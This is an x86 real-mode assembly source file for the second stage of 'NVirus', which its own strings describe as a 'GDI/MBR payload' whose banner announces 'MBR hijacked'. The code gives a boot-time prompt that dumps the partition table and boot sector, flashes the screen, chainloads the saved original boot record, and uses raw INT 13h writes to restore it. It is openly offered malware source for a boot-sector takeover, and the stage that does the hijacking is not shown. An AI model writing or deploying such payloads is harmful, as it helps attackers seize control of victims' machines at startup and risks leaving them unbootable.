; NVirus - stage 2 BIOS CLI
; nasm -f bin stage2.asm -o stage2.bin   (padded to 4096)
BITS 16
ORG 0x8000

boot_drive: db 0
attr:       db 0x1E
cur_attr:   db 0x07
cmdline:    times 64 db 0

stage2:
    cli
    xor ax, ax
    mov ds, ax
    mov es, ax
    mov ss, ax
    mov sp, 0x7C00
    sti
    mov al, [0x0500]
    mov [boot_drive], al

    call cls
    mov si, banner
    call puts

main:
    mov si, prompt
    call puts
    mov di, cmdline
    call readline
    call upcase
    call parse
    cmp byte [si], 0
    je main

    mov di, s_help
    call streq
    jc c_help
    mov di, s_cls
    call streq
    jc c_cls
    mov di, s_ver
    call streq
    jc c_ver
    mov di, s_time
    call streq
    jc c_time
    mov di, s_part
    call streq
    jc c_part
    mov di, s_dump
    call streq
    jc c_dump
    mov di, s_eyes
    call streq
    jc c_eyes
    mov di, s_boot
    call streq
    jc c_boot
    mov di, s_restore
    call streq
    jc c_restore
    mov di, s_reboot
    call streq
    jc c_reboot
    mov di, s_off
    call streq
    jc c_off
    mov si, m_unk
    call puts
    jmp main

; ---------------------------------------------------------- commands
c_help:
    mov si, m_help
    call puts
    jmp main

c_cls:
    call cls
    jmp main

c_ver:
    mov si, m_ver
    call puts
    jmp main

c_time:
    mov ah, 2
    int 0x1A
    mov al, ch
    call puthex8
    mov al, ':'
    call putc
    mov al, cl
    call puthex8
    mov al, ':'
    call putc
    mov al, dh
    call puthex8
    mov si, m_utc
    call puts
    mov ah, 4
    int 0x1A
    mov al, ch
    call puthex8
    mov al, cl
    call puthex8
    mov al, '-'
    call putc
    mov al, dh
    call puthex8
    mov al, '-'
    call putc
    mov al, dl
    call puthex8
    call newline
    jmp main

c_part:
    xor bp, bp
.l: mov bx, 0x7DBE
    mov ax, bp
    shl ax, 4
    add bx, ax
    mov al, [bx]
    call puthex8
    mov al, ' '
    call putc
    mov al, [bx+4]
    call puthex8
    mov al, ' '
    call putc
    mov eax, [bx+8]
    call puthex32
    mov al, ' '
    call putc
    mov eax, [bx+12]
    call puthex32
    call newline
    inc bp
    cmp bp, 4
    jb .l
    jmp main

c_dump:
    xor bx, bx
.l: mov al, [bx+0x7C00]
    call puthex8
    mov al, ' '
    call putc
    inc bx
    test bl, 15
    jnz .n
    call newline
.n: cmp bx, 512
    jb .l
    call newline
    jmp main

c_eyes:
    mov si, m_eyes
    call puts
    mov byte [attr], 0x1E
.l: mov ax, 0x0600
    mov bh, [attr]
    xor cx, cx
    mov dx, 0x184F
    int 0x10

    mov si, eye_txt
    mov dh, 11
    mov dl, 24
.next:
    lodsb
    or al, al
    jz .done
    push ax
    xor bh, bh
    mov ah, 2
    int 0x10
    pop ax
    mov bl, 0x0F
    xor bh, bh
    mov cx, 1
    mov ah, 0x09
    int 0x10
    inc dl
    jmp .next
.done:
    add byte [attr], 2
    mov ax, 0x8600
    xor cx, cx
    mov dx, 0x6000
    int 0x15
    mov ah, 1
    int 0x16
    jz .l
    xor ah, ah
    int 0x16
    call cls
    jmp main

c_boot:
    mov si, m_boot
    call puts
    mov si, dap_boot
    mov ah, 0x42
    mov dl, [boot_drive]
    int 0x13
    jc .err
    mov dl, [boot_drive]
    jmp 0x0000:0x7C00
.err:
    mov si, m_rderr
    call puts
    jmp main

c_restore:
    mov si, m_rest
    call puts
    mov si, dap_rest
    mov ah, 0x42
    mov dl, [boot_drive]
    int 0x13
    jc .err
    cmp word [0x3000+510], 0xAA55
    jne .err
    mov si, dap_restw
    mov ah, 0x43
    xor al, al
    mov dl, [boot_drive]
    int 0x13
    jc .err
    mov si, m_ok
    call puts
    jmp main
.err:
    mov si, m_rderr
    call puts
    jmp main

c_reboot:
    mov si, m_rb
    call puts
    cli
    mov al, 0xFE
    out 0x64, al
    hlt

c_off:
    mov si, m_off
    call puts
    mov ax, 0x5307
    mov bx, 0x0001
    mov cx, 0x0003
    int 0x15
    cli
    hlt

; ---------------------------------------------------------- helpers
streq:
    push si
    push di
.l: mov al, [si]
    mov bl, [di]
    cmp al, bl
    jne .no
    or al, al
    jz .yes
    inc si
    inc di
    jmp .l
.no: pop di
    pop si
    clc
    ret
.yes: pop di
    pop si
    stc
    ret

upcase:
    mov si, cmdline
.l: mov al, [si]
    or al, al
    jz .d
    cmp al, 'a'
    jb .n
    cmp al, 'z'
    ja .n
    sub al, 32
    mov [si], al
.n: inc si
    jmp .l
.d: ret

parse:
    mov si, cmdline
.a: cmp byte [si], ' '
    jne .b
    inc si
    jmp .a
.b: mov di, si
.c: mov al, [di]
    or al, al
    jz .d
    cmp al, ' '
    je .e
    inc di
    jmp .c
.e: mov byte [di], 0
    inc di
.f: cmp byte [di], ' '
    jne .d
    inc di
    jmp .f
.d: ret

readline:
    xor cx, cx
.l: xor ah, ah
    int 0x16
    cmp al, 13
    je .enter
    cmp al, 8
    je .bs
    or al, al
    jz .l
    cmp al, 32
    jb .l
    cmp cx, 60
    jae .l
    mov [di], al
    inc di
    inc cx
    call putc
    jmp .l
.bs: test cx, cx
    jz .l
    dec di
    dec cx
    mov byte [di], 0
    mov al, 8
    call putc
    mov al, ' '
    call putc
    mov al, 8
    call putc
    jmp .l
.enter:
    mov byte [di], 0
    call newline
    ret

cls:
    mov ax, 0x0003
    int 0x10
    mov ax, 0x0600
    mov bh, 0x07
    xor cx, cx
    mov dx, 0x184F
    int 0x10
    mov ah, 2
    xor bh, bh
    xor dx, dx
    int 0x10
    ret

puts:
    lodsb
    or al, al
    jz .d
    call putc
    jmp puts
.d: ret

putc:
    push bx
    mov ah, 0x0E
    mov bh, [cur_attr]
    int 0x10
    pop bx
    ret

newline:
    mov al, 13
    call putc
    mov al, 10
    call putc
    ret

hexnib:
    and al, 0x0F
    add al, '0'
    cmp al, '9'
    jbe .p
    add al, 7
.p: call putc
    ret

puthex8:
    push ax
    shr al, 4
    call hexnib
    pop ax
    call hexnib
    ret

puthex32:
    push eax
    shr eax, 24
    call puthex8
    pop eax
    push eax
    shr eax, 16
    call puthex8
    pop eax
    push eax
    shr eax, 8
    call puthex8
    pop eax
    call puthex8
    ret

; ---------------------------------------------------------- data
s_help:    db "HELP", 0
s_cls:     db "CLS", 0
s_ver:     db "VER", 0
s_time:    db "TIME", 0
s_part:    db "PART", 0
s_dump:    db "DUMP", 0
s_eyes:    db "EYES", 0
s_boot:    db "BOOT", 0
s_restore: db "RESTORE", 0
s_reboot:  db "REBOOT", 0
s_off:     db "OFF", 0

banner: db "NVirus BIOS CLI  v1.0", 13, 10
        db "MBR hijacked. BOOT chains the original loader, RESTORE puts it back.", 13, 10, 13, 10, 0
prompt: db "NV> ", 0
crlf:   db 13, 10, 0
eye_txt: db " (o) (o)   N V I R U S   (o) (o) ", 0
m_help: db "HELP CLS VER TIME PART DUMP EYES BOOT RESTORE REBOOT OFF", 13, 10, 0
m_ver:  db "NVirus 1.0 - GDI/MBR payload", 13, 10, 0
m_unk:  db "Unknown command. HELP for list.", 13, 10, 0
m_eyes: db "Flashing. Any key to stop.", 13, 10, 0
m_boot: db "Chainloading original MBR...", 13, 10, 0
m_rest: db "Restoring original MBR...", 13, 10, 0
m_ok:   db "Done.", 13, 10, 0
m_rderr:db "Disk error.", 13, 10, 0
m_rb:   db "Rebooting...", 13, 10, 0
m_off:  db "Power off.", 13, 10, 0
m_utc:  db " UTC  ", 0

dap_boot:  db 16, 0
           dw 1
           dw 0x7C00
           dw 0x0000
           dq 1
dap_rest:  db 16, 0
           dw 1
           dw 0x3000
           dw 0x0000
           dq 1
dap_restw: db 16, 0
           dw 1
           dw 0x3000
           dw 0x0000
           dq 0

times 4096-($-$$) db 0